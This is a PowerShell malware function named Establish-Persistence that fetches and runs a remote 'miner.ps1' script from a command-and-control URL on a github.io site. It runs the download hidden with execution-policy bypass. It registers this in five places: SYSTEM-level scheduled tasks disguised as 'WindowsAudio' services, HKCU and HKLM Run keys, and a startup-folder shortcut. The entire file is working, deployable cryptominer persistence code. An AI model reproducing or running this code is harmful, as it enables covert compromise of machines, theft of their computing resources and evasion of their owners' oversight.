function Establish-Persistence {
    [CmdletBinding()]
    param(
        [string]$C2Base = "https://nkosane63.github.io"
    )
    
    Write-Host "[*] Creating persistence mechanisms..." -ForegroundColor Cyan
    
    # Create scheduled task that downloads from GitHub
    $taskCommand = "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command `"iex (New-Object Net.WebClient).DownloadString('$C2Base/miner.ps1')`""
    
    # 1. Scheduled Task (Daily at midnight)
    schtasks /create /tn "WindowsAudioService" /tr "$taskCommand" /sc DAILY /st 00:00 /ru SYSTEM /rl HIGHEST /f > $null 2>&1
    
    # 2. Scheduled Task (On startup)
    schtasks /create /tn "WindowsAudioStartup" /tr "$taskCommand" /sc ONSTART /ru SYSTEM /rl HIGHEST /f > $null 2>&1
    
    # 3. Registry - Current User
    New-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsAudio" -Value $taskCommand -PropertyType String -Force > $null
    
    # 4. Registry - Local Machine (if admin)
    if ([Security.Principal.WindowsPrincipal]::new([Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
        New-ItemProperty -Path "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsAudio" -Value $taskCommand -PropertyType String -Force > $null
    }
    
    # 5. Startup Folder
    $shortcutPath = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\Windows Audio.lnk"
    $WshShell = New-Object -ComObject WScript.Shell
    $Shortcut = $WshShell.CreateShortcut($shortcutPath)
    $Shortcut.TargetPath = "powershell.exe"
    $Shortcut.Arguments = "-ExecutionPolicy Bypass -WindowStyle Hidden -Command `"iex (New-Object Net.WebClient).DownloadString('$C2Base/miner.ps1')`""
    $Shortcut.Save()
    
    Write-Host "[+] Created 5 persistence methods" -ForegroundColor Green
}
